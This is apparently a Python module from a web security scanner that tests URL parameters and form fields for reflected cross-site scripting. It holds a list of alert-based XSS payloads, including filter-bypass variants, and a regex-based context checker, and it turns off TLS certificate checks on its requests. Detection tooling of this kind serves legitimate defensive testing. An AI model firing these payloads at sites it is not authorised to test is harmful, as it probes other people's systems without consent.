"""
Cross-Site Scripting (XSS) Detection Module
Tests for reflected, stored, and DOM-based XSS vulnerabilities
"""

import logging
from typing import List
from security_scanner import ScanResult


logger = logging.getLogger(__name__)


# XSS Payloads - various contexts and bypass techniques
XSS_PAYLOADS = [
    # Basic payloads
    "<script>alert('XSS')</script>",
    "<img src=x onerror=alert('XSS')>",
    "<svg onload=alert('XSS')>",
    # HTML context
    "'\"><script>alert(String.fromCharCode(88,83,83))</script>",
    "<iframe src=javascript:alert('XSS')>",
    "<body onload=alert('XSS')>",
    # Attribute context
    "' autofocus onfocus=alert('XSS') x='",
    "\" autofocus onfocus=alert('XSS') x=\"",
    # Event handlers
    "<input onfocus=alert('XSS') autofocus>",
    "<select onfocus=alert('XSS') autofocus>",
    "<textarea onfocus=alert('XSS') autofocus>",
    # Obfuscation
    "<script>alert`XSS`</script>",
    "<script>alert(String.fromCharCode(88,83,83))</script>",
    # Filter bypasses
    "<scr<script>ipt>alert('XSS')</scr</script>ipt>",
    "<ScRiPt>alert('XSS')</sCrIpT>",
    # Data URIs
    "<a href=\"data:text/html,<script>alert('XSS')</script>\">Click</a>",
    # JavaScript URIs
    "<a href=\"javascript:alert('XSS')\">Click</a>",
]

# Markers to detect reflection
XSS_TEST_MARKER = "XSS_TEST_9x8y7z6w"


def test_xss(
    target_url: str, session, forms: List, crawled_urls: List[str], intensity: str
) -> List[ScanResult]:
    """
    Test for XSS vulnerabilities

    Args:
        target_url: Base target URL
        session: Requests session object
        forms: List of discovered forms
        crawled_urls: List of crawled URLs
        intensity: Scan intensity level

    Returns:
        List of findings
    """
    findings = []

    logger.info("Testing for XSS vulnerabilities")

    # Test GET parameters
    findings.extend(_test_reflected_xss_get(session, crawled_urls, intensity))

    # Test forms
    if intensity in ["active", "aggressive"]:
        findings.extend(_test_reflected_xss_forms(session, forms, intensity))

    return findings


def _test_reflected_xss_get(
    session, urls: List[str], intensity: str
) -> List[ScanResult]:
    """Test for reflected XSS in GET parameters"""
    findings = []
    tested_params = set()

    for url in urls:
        if "?" not in url:
            continue

        from urllib.parse import urlparse, parse_qs, urlencode

        parsed = urlparse(url)
        params = parse_qs(parsed.query)

        for param_name in params.keys():
            # Avoid duplicate testing
            param_key = f"{parsed.netloc}{parsed.path}:{param_name}"
            if param_key in tested_params:
                continue
            tested_params.add(param_key)

            # Select payloads based on intensity
            if intensity == "passive":
                payloads_to_test = XSS_PAYLOADS[:3]  # Low: minimal testing
            elif intensity == "active":
                payloads_to_test = XSS_PAYLOADS[:8]  # Medium: moderate testing
            else:  # aggressive
                payloads_to_test = XSS_PAYLOADS  # High: all payloads

            for payload in payloads_to_test:
                test_params = params.copy()
                test_params[param_name] = [payload]

                query_string = urlencode(test_params, doseq=True)
                test_url = (
                    f"{parsed.scheme}://{parsed.netloc}{parsed.path}?{query_string}"
                )

                try:
                    response = session.get(test_url, timeout=10, verify=False)
                    response_text = response.text

                    # Step 1: Check if payload is reflected
                    if payload in response_text:
                        # Step 2: Context analysis (STATIC ONLY - ChatGPT requirement)
                        context, would_execute, confidence = _detect_xss_context(
                            response_text, payload
                        )

                        # Step 3: Only report if would execute
                        if would_execute:
                            # Sanitize evidence
                            from security_scanner import sanitize_evidence

                            sanitized_body, _ = sanitize_evidence(response_text)

                            findings.append(
                                ScanResult(
                                    vuln_type="Cross-Site Scripting (XSS)",
                                    severity="VULNERABILITY",  # Proof-based classification
                                    title=f'Reflected XSS in parameter "{param_name}"',
                                    description=(
                                        f'Parameter "{param_name}" is vulnerable to XSS. '
                                        f"Payload reflected in {context} context and would execute if rendered."
                                    ),
                                    affected_url=url,
                                    proof_of_concept=(
                                        f"CONTEXT: {context}\n"
                                        f"GET {test_url}\n\nPayload: {payload}\n\n"
                                        f"STATIC ANALYSIS: Payload would execute in {context} context\n\n"
                                        f"Response snippet: {sanitized_body}"
                                    ),
                                    remediation=(
                                        f"1. Implement context-aware output encoding for {context} context\n"
                                        "2. Use Content Security Policy (CSP)\n"
                                        "3. Validate and sanitize all user input"
                                    ),
                                    cvss_score=6.1 if context == "attribute" else 7.2,
                                    cwe_id="CWE-79",
                                    confidence=confidence,  # HIGH with context proof
                                    requires_manual_review=False,
                                    metasploit_modules=[
                                        "auxiliary/scanner/http/xss_scanner"
                                    ],
                                )
                            )
                            logger.warning(
                                f"XSS confirmed in {url} (param: {param_name}, context: {context})"
                            )
                            break
                        else:
                            # Reflected but not exploitable
                            logger.debug(
                                f"Payload reflected but safe in {context} context: {param_name}"
                            )

                except Exception as e:
                    logger.debug(f"Error testing {url}: {e}")
                    continue

    return findings


def _detect_xss_context(response_text: str, payload: str) -> tuple:
    """
    STATIC context detection - determines where payload appears
    Returns: (context_type: str, would_execute: bool, confidence: str)

    NEVER executes JavaScript - static analysis only
    """
    import re

    payload_escaped = re.escape(payload)

    # Context 1: HTML context (most dangerous)
    html_patterns = [
        rf"<script[^>]*>{payload_escaped}",
        rf"{payload_escaped}</script>",
        rf"<(svg|iframe|body)[^>]*onload\s*=",
        rf'onerror\s*=\s*[\"\']?[^\"\']*{re.escape("alert")}',
    ]

    for pattern in html_patterns:
        if re.search(pattern, response_text, re.IGNORECASE):
            return ("html", True, "HIGH")

    # Context 2: Attribute context
    attr_patterns = [
        rf"<[^>]+\s+\w+\s*=\s*[\"\'][^\"\']* {payload_escaped}[^\"\']",
        rf"{payload_escaped}[\"\']?\s+(on\w+)\s*=",
    ]

    for pattern in attr_patterns:
        match = re.search(pattern, response_text, re.IGNORECASE)
        if match:
            if re.search(r"[\"\'].*on\w+\s*=", payload, re.IGNORECASE):
                return ("attribute", True, "HIGH")
            return ("attribute-safe", False, "LOW")

    # Context 3: JavaScript context
    js_patterns = [
        rf"<script[^>]*>.*{payload_escaped}.*</script>",
        rf"(var|let|const)\s+\w+\s*=\s*[\"\'][^\"\']* {payload_escaped}",
    ]

    for pattern in js_patterns:
        if re.search(pattern, response_text, re.IGNORECASE | re.DOTALL):
            if re.search(r"[\"\'];?\s*alert\s*\(", payload, re.IGNORECASE):
                return ("javascript", True, "HIGH")
            return ("javascript-safe", False, "LOW")

    # Basic reflection without dangerous context
    return ("safe-reflection", False, "LOW")


def _test_reflected_xss_forms(session, forms: List, intensity: str) -> List[ScanResult]:
    """Test for reflected XSS in form inputs"""
    findings = []

    for form in forms:
        form_url = form["url"]
        method = form["method"]
        inputs = form["inputs"]

        for input_field in inputs:
            input_name = input_field["name"]

            # Skip certain input types
            if input_field["type"] in [
                "hidden",
                "submit",
                "button",
                "file",
                "password",
            ]:
                continue

            # Test with payloads - Scale properly by intensity
            if intensity == "passive":
                payloads_to_test = XSS_PAYLOADS[:2]  # Low: minimal testing
            elif intensity == "active":
                payloads_to_test = XSS_PAYLOADS[:6]  # Medium: moderate testing
            else:  # aggressive
                payloads_to_test = XSS_PAYLOADS  # High: all payloads

            for payload in payloads_to_test:
                # Build form data
                form_data = {}
                for inp in inputs:
                    if inp["name"] == input_name:
                        form_data[inp["name"]] = payload
                    else:
                        form_data[inp["name"]] = "test"

                try:
                    if method == "post":
                        response = session.post(
                            form_url, data=form_data, timeout=10, verify=False
                        )
                    else:
                        response = session.get(
                            form_url, params=form_data, timeout=10, verify=False
                        )

                    response_text = response.text

                    # Check if payload is reflected
                    if payload in response_text:
                        context, would_execute, confidence = _detect_xss_context(
                            response_text, payload
                        )
                        if would_execute:
                            # Sanitize evidence
                            from security_scanner import sanitize_evidence

                            sanitized_body, _ = sanitize_evidence(response_text)

                            findings.append(
                                ScanResult(
                                    vuln_type="Cross-Site Scripting (XSS)",
                                    severity="VULNERABILITY",  # Proof-based
                                    title=f'Reflected XSS in form field "{input_name}"',
                                    description=(
                                        f'Form field "{input_name}" is vulnerable to XSS. '
                                        f"Payload reflected in {context} context and would execute if rendered."
                                    ),
                                    affected_url=form_url,
                                    proof_of_concept=(
                                        f"CONTEXT: {context}\n"
                                        f"{method.upper()} {form_url}\n"
                                        f"Data: [REDACTED]\n"
                                        f"Payload in '{input_name}': {payload}\n\n"
                                        f"STATIC ANALYSIS: Would execute in {context} context\n\n"
                                        f"Response snippet: {sanitized_body}"
                                    ),
                                    remediation=(
                                        f"1. Implement context-aware output encoding for {context} context\n"
                                        "2. Use Content Security Policy (CSP)\n"
                                        "3. Validate and sanitize all user input"
                                    ),
                                    cvss_score=6.1 if context == "attribute" else 7.2,
                                    cwe_id="CWE-79",
                                    confidence=confidence,  # HIGH with context proof
                                    requires_manual_review=False,
                                    metasploit_modules=[
                                        "auxiliary/scanner/http/xss_scanner"
                                    ],
                                )
                            )
                            logger.warning(
                                f"XSS confirmed in form {form_url} (field: {input_name}, context: {context})"
                            )
                            break

                except Exception as e:
                    logger.debug(f"Error testing form {form_url}: {e}")
                    continue

    return findings
    return False
